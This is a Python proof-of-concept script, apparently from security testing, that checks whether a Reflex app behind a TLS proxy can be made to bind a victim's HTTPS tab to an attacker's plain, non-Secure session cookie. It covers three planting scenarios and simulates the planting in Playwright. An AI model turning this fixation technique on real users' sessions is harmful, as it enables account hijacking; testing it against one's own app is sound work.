"""Cookie fixation / downgrade through a TLS-terminating proxy.

An attacker gets their OWN plain (non-Secure) session cookie by POSTing /_reflex/session with an http:// Origin, then plants it
in the victim's cookie jar for the host (what a MITM on any http://<host> response, or a sibling subdomain, can do; simulated with
add_cookies). The victim then uses the HTTPS app. Which session does the server bind the victim's tab to?
usage: python d_tls_fixation.py https://<host>:<tls port>
"""
import json
import ssl
import sys
import time
import urllib.request

from playwright.sync_api import sync_playwright

URL = sys.argv[1].rstrip("/")
HOST = URL.split("//")[1].split(":")[0]
HTTP_ORIGIN = URL.replace("https://", "http://")
NAME = "reflex_session_4327e90fea3a"
sslctx = ssl._create_unverified_context()
op = urllib.request.build_opener(urllib.request.ProxyHandler({}), urllib.request.HTTPSHandler(context=sslctx))


def req(path, method="GET", origin=None, cookie=None, data=None):
    r = urllib.request.Request(URL + path, data=data, method=method)
    r.add_header("Content-Type", "application/json")
    if origin:
        r.add_header("Origin", origin)
    if cookie:
        r.add_header("Cookie", cookie)
    try:
        with op.open(r, timeout=10) as resp:
            return resp.status, resp.headers.get_all("Set-Cookie") or [], resp.read().decode()
    except urllib.error.HTTPError as e:
        return e.code, [], e.read().decode()


# attacker's own plain cookie
st, sc, body = req("/_reflex/session", "POST", origin=HTTP_ORIGIN, data=b"{}")
plain = next(c.split(";")[0].split("=", 1)[1] for c in sc if c.startswith(NAME + "="))
att = json.loads(req("/api/ctxinfo", "POST", origin=HTTP_ORIGIN, cookie=f"{NAME}={plain}")[2])["session"]
print("attacker session:", att[:12], "| Set-Cookie names for http Origin:", [c.split("=")[0] for c in sc])


def wait_text(pg, sel, want=None, timeout=20):
    end = time.time() + timeout
    last = None
    while time.time() < end:
        try:
            last = pg.inner_text(sel, timeout=1000)
            if want is None or last == want:
                return last
        except Exception:
            pass
        time.sleep(0.2)
    return last


def plant(ctx):
    ctx.add_cookies([{"name": NAME, "value": plain, "domain": HOST, "path": "/", "httpOnly": True, "secure": False, "sameSite": "Lax"}])


def page_session(pg):
    return pg.evaluate("""async (u) => { const r = await fetch(u + "/api/ctxinfo", {method: "POST", credentials: "include"});
        return (await r.json()).session; }""", URL)


def jar(ctx):
    return [(c["name"][:8], c["secure"]) for c in ctx.cookies()]


with sync_playwright() as p:
    b = p.chromium.launch(executable_path="/opt/pw-browsers/chromium", args=["--ignore-certificate-errors"])
    setc = []

    def open_page(ctx):
        pg = ctx.new_page()
        cdp = ctx.new_cdp_session(pg)
        cdp.send("Network.enable")
        cdp.on("Network.responseReceivedExtraInfo", lambda e: setc.extend(
            line.split("=", 1)[0] + " | " + "; ".join(a.strip() for a in line.split(";")[1:])
            for k, v in e.get("headers", {}).items() if k.lower() == "set-cookie" for line in v.split("\n")))
        return pg

    # (a) planted BEFORE the victim's first HTTPS visit
    ctx = b.new_context(ignore_https_errors=True)
    plant(ctx)
    pg = open_page(ctx)
    pg.goto(URL + "/"); wait_text(pg, "#count", "0"); time.sleep(2)
    s = page_session(pg)
    print("(a) victim https session:", s[:12] if s else s, "== attacker?", s == att, "| jar:", jar(ctx))
    print("    Set-Cookie seen by the https page:", sorted(set(setc)))
    for _ in range(2):
        pg.click("#inc"); time.sleep(0.2)
    tok = pg.evaluate("() => window.sessionStorage.getItem('token') || Object.entries(window.sessionStorage).map(e => e.join('=')).join(' ')")
    print("    victim tab storage:", (tok or "")[:120])
    pg.reload(); print("    after reload count:", wait_text(pg, "#count", "2", 10), "session same:", page_session(pg) == s)
    ctx.close()

    # (b) victim already has a Secure session; attacker then plants the plain cookie
    setc.clear()
    ctx = b.new_context(ignore_https_errors=True)
    pg = open_page(ctx)
    pg.goto(URL + "/"); wait_text(pg, "#count", "0"); time.sleep(2)
    s0 = page_session(pg)
    pg.click("#inc"); pg.click("#inc"); pg.click("#inc"); time.sleep(0.5)
    plant(ctx)
    pg.reload(); c = wait_text(pg, "#count", "3", 10); s1 = page_session(pg)
    print("(b) before plant:", s0[:12], "after plant+reload:", s1[:12], "== attacker?", s1 == att, "count:", c, "| jar:", jar(ctx))
    # (b2) the Secure cookie disappears (expired/evicted), only the planted plain one remains
    secure = [c for c in ctx.cookies() if c["name"].startswith("__Host-")]
    ctx.clear_cookies(); plant(ctx)
    pg.reload(); c = wait_text(pg, "#count", None, 10); time.sleep(1.5); c = pg.inner_text("#count"); s2 = page_session(pg)
    print("(b2) only planted plain cookie, https page -> session:", s2[:12] if s2 else s2, "== attacker?", s2 == att, "== victim?", s2 == s0, "count:", c, "| jar:", jar(ctx))
    ctx.close()
    b.close()
